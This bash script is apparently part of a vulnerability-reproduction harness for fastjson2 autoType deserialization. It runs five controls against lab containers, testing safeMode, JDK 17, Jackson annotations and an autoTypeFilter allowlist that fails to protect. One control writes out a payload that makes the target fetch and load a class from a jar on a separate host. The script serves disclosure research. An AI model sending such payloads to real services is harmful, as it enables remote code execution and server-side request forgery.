#!/usr/bin/env bash
# Controls that bound the finding.
set -euo pipefail
. "$(cd "$(dirname "$0")" && pwd)/lib.sh"
mkdir -p "${EVIDENCE}"
PASS=0; FAILED=0
check() { if marker_set; then got=marker; else got=nomarker; fi
  if [ "${got}" = "$2" ]; then echo "  OK   ${1}: ${got}"; PASS=$((PASS+1));
  else echo "  FAIL ${1}: got ${got}, expected ${2}"; FAILED=$((FAILED+1)); fi; }
fetches() { compose logs artifact 2>/dev/null | grep -c 'GET /probe' || true; }

banner "CONTROL 1 — no polymorphic type on the parse path (plain JSON.parse)"
echo "  fastjson2 ignores @type entirely when nothing forces autoType."
bring_up false eclipse-temurin:8-jdk
req POST '/parse?mode=default' "${PAYLOAD}" | tee "${EVIDENCE}/c1-default.json"; echo
sleep 2; check "plain JSON.parse" nomarker; echo "  outbound fetches: $(fetches)"
tear_down

banner "CONTROL 2 — safeMode=true (the vendor-recommended mitigation)"
bring_up true eclipse-temurin:8-jdk
req GET /info | tee "${EVIDENCE}/c2-info.json"; echo
req POST '/parse?mode=seealso' "${PAYLOAD}" | tee "${EVIDENCE}/c2-safemode.json"; echo
sleep 2; check "safeMode=true" nomarker; echo "  outbound fetches: $(fetches)  <- 0 means it never even reached out"
tear_down

banner "CONTROL 3 — JDK 17 (expect SSRF, not code execution)"
bring_up false eclipse-temurin:17-jdk
req POST '/parse?mode=seealso' "${PAYLOAD}" | tee "${EVIDENCE}/c3-jdk17.json"; echo
sleep 2; check "JDK 17" nomarker
echo "  outbound fetches: $(fetches)  <- non-zero: the SSRF half still occurs on modern JDKs"
tear_down

banner "CONTROL 4 — Jackson-annotated model, zero fastjson annotations"
echo "  fastjson2 honours @JsonSubTypes because useJacksonAnnotation defaults to true."
bring_up false eclipse-temurin:8-jdk
req POST '/parse?mode=jackson' "${PAYLOAD_JACKSON}" | tee "${EVIDENCE}/c4-jackson.json"; echo
sleep 2; check "Jackson @JsonSubTypes model (expected VULNERABLE)" marker
tear_down

banner "CONTROL 5 — autoTypeFilter(\"com.example.\") allowlist"
echo "  Reads as 'only com.example.* may be deserialised'. fastjson2 treats it as an"
echo "  allow-MORE hook: a non-match returns null and FALLS THROUGH to normal autoType."
bring_up false eclipse-temurin:8-jdk
req POST '/parse?mode=allowlist' '{"@type":"jar:http:..artifact:8000.probe!.POC"}' | tee "${EVIDENCE}/c5-allowlist.json"; echo
sleep 2; check "autoTypeFilter allowlist (expected NOT to protect)" marker
tear_down

echo; echo "controls passed: ${PASS}   failed: ${FAILED}"
exit $([ "${FAILED}" -eq 0 ] && echo 0 || echo 1)
